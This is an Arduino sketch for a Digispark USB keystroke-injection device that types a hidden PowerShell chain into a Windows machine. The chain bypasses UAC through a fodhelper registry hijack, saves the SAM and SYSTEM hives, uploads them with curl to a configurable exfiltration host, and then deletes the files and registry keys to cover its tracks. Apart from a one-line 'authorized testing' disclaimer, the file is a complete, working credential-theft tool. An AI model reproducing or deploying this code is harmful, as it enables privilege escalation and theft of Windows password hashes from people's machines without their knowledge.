/*
 * sam_dump.ino — dump SAM + SYSTEM hives via reg save, upload over HTTP
 *
 * Config: set EXFIL_HOST and EXFIL_PORT below.
 *
 * Chain:
 *   1. UAC bypass via fodhelper registry hijack (no GUI, no prompt)
 *   2. reg save HKLM\SAM and HKLM\SYSTEM to %TEMP%
 *   3. Upload both files via multipart POST (curl, built into Win10+)
 *   4. Delete the temp hive files
 *
 * Receive with any HTTP server that handles multipart uploads, e.g.:
 *   python3 -c "import http.server; http.server.test()" -m http.server 8080
 *   or upload-server: https://github.com/Densaugeo/uploadserver
 *
 * Board: Digispark (Default - 16.5mhz)   Library: DigiKeyboard.h
 * FOR AUTHORIZED TESTING AND CTF ENVIRONMENTS ONLY.
 */

#include "DigiKeyboard.h"
#include "common.h"

#define EXFIL_HOST "192.168.1.1"
#define EXFIL_PORT "8080"

void setup(void) { pinMode(LED, OUTPUT); DigiKeyboard.sendKeyStroke(0); }

void loop(void) {
    blink(2, 400);

    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(800);

    /*
     * fodhelper UAC bypass — write an ms-settings handler to HKCU, spawn
     * fodhelper.exe; Windows auto-elevates it and runs our command as admin.
     */
    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -Command \"");
    DigiKeyboard.print(
        /* 1. set up fodhelper hijack */
        "$c='HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command';"
        "New-Item $c -Force|Out-Null;"
        "New-ItemProperty -Path $c -Name DelegateExecute -Value '' -Force|Out-Null;"

        /* 2. the elevated payload: reg save + curl upload */
        "$cmd='powershell -WindowStyle Hidden -NonInteractive -Command"
            " \\\"reg save HKLM\\\\SAM $env:TEMP\\\\~s.hv /y 2>$null;"
            " reg save HKLM\\\\SYSTEM $env:TEMP\\\\~y.hv /y 2>$null;"
            " curl -s -F s=@\\\"$env:TEMP\\\\~s.hv\\\""
            " -F y=@\\\"$env:TEMP\\\\~y.hv\\\""
            " http://" EXFIL_HOST ":" EXFIL_PORT "/;"
            " Remove-Item $env:TEMP\\\\~s.hv,$env:TEMP\\\\~y.hv -Force\\\"';"
        "Set-ItemProperty -Path $c -Name '(default)' -Value $cmd -Force;"

        /* 3. trigger elevation */
        "Start-Process fodhelper.exe -WindowStyle Hidden;"
        "Start-Sleep 4;"

        /* 4. clean up registry */
        "Remove-Item 'HKCU:\\Software\\Classes\\ms-settings' -Recurse -Force\""
    );

    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(6000);

    blink(3, 150);
    for (;;) {}
}
